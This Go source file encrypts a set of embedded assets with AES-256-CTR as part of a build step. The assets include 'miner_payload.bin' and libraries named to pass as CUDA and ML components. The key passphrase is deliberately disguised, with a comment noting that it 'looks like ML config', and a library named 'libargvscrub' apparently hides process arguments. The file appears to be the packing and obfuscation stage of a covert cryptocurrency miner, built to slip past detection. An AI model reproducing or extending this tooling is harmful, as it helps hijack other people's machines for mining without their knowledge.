package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"fmt"
	"io"
	"os"
	"path/filepath"
)

// Encryption uses AES-256-CTR with a key derived from a passphrase
// The encrypted files have a random 16-byte IV prepended

const encryptionPassphrase = "torch.cuda.inference.v2.model.weights" // Looks like ML config

func deriveKey(passphrase string) []byte {
	hash := sha256.Sum256([]byte(passphrase))
	return hash[:]
}

func encryptData(plaintext []byte) ([]byte, error) {
	key := deriveKey(encryptionPassphrase)
	
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	
	// Create random IV
	iv := make([]byte, aes.BlockSize)
	if _, err := io.ReadFull(rand.Reader, iv); err != nil {
		return nil, err
	}
	
	// Encrypt
	ciphertext := make([]byte, len(plaintext))
	stream := cipher.NewCTR(block, iv)
	stream.XORKeyStream(ciphertext, plaintext)
	
	// Prepend IV
	return append(iv, ciphertext...), nil
}

func decryptData(ciphertext []byte) ([]byte, error) {
	if len(ciphertext) < aes.BlockSize {
		return nil, fmt.Errorf("ciphertext too short")
	}
	
	key := deriveKey(encryptionPassphrase)
	
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	
	// Extract IV
	iv := ciphertext[:aes.BlockSize]
	ciphertext = ciphertext[aes.BlockSize:]
	
	// Decrypt
	plaintext := make([]byte, len(ciphertext))
	stream := cipher.NewCTR(block, iv)
	stream.XORKeyStream(plaintext, ciphertext)
	
	return plaintext, nil
}

// EncryptAssets encrypts all assets in embedded_assets/ and writes to embedded_assets_enc/
func EncryptAssets() error {
	srcDir := "embedded_assets"
	dstDir := "embedded_assets_enc"
	
	if err := os.MkdirAll(dstDir, 0755); err != nil {
		return err
	}
	
	files := []string{
		"miner_payload.bin",
		"libpearlkernel.so",
		"libcudart.so.13",
		"libargvscrub.so",
	}
	
	for _, f := range files {
		srcPath := filepath.Join(srcDir, f)
		dstPath := filepath.Join(dstDir, f+".enc")
		
		plaintext, err := os.ReadFile(srcPath)
		if err != nil {
			return fmt.Errorf("read %s: %w", srcPath, err)
		}
		
		ciphertext, err := encryptData(plaintext)
		if err != nil {
			return fmt.Errorf("encrypt %s: %w", f, err)
		}
		
		if err := os.WriteFile(dstPath, ciphertext, 0644); err != nil {
			return fmt.Errorf("write %s: %w", dstPath, err)
		}
		
		fmt.Printf("Encrypted %s -> %s (%d -> %d bytes)\n", f, dstPath, len(plaintext), len(ciphertext))
	}
	
	return nil
}

// For build tool usage
func main_encrypt() {
	if err := EncryptAssets(); err != nil {
		fmt.Fprintf(os.Stderr, "Error: %v\n", err)
		os.Exit(1)
	}
}
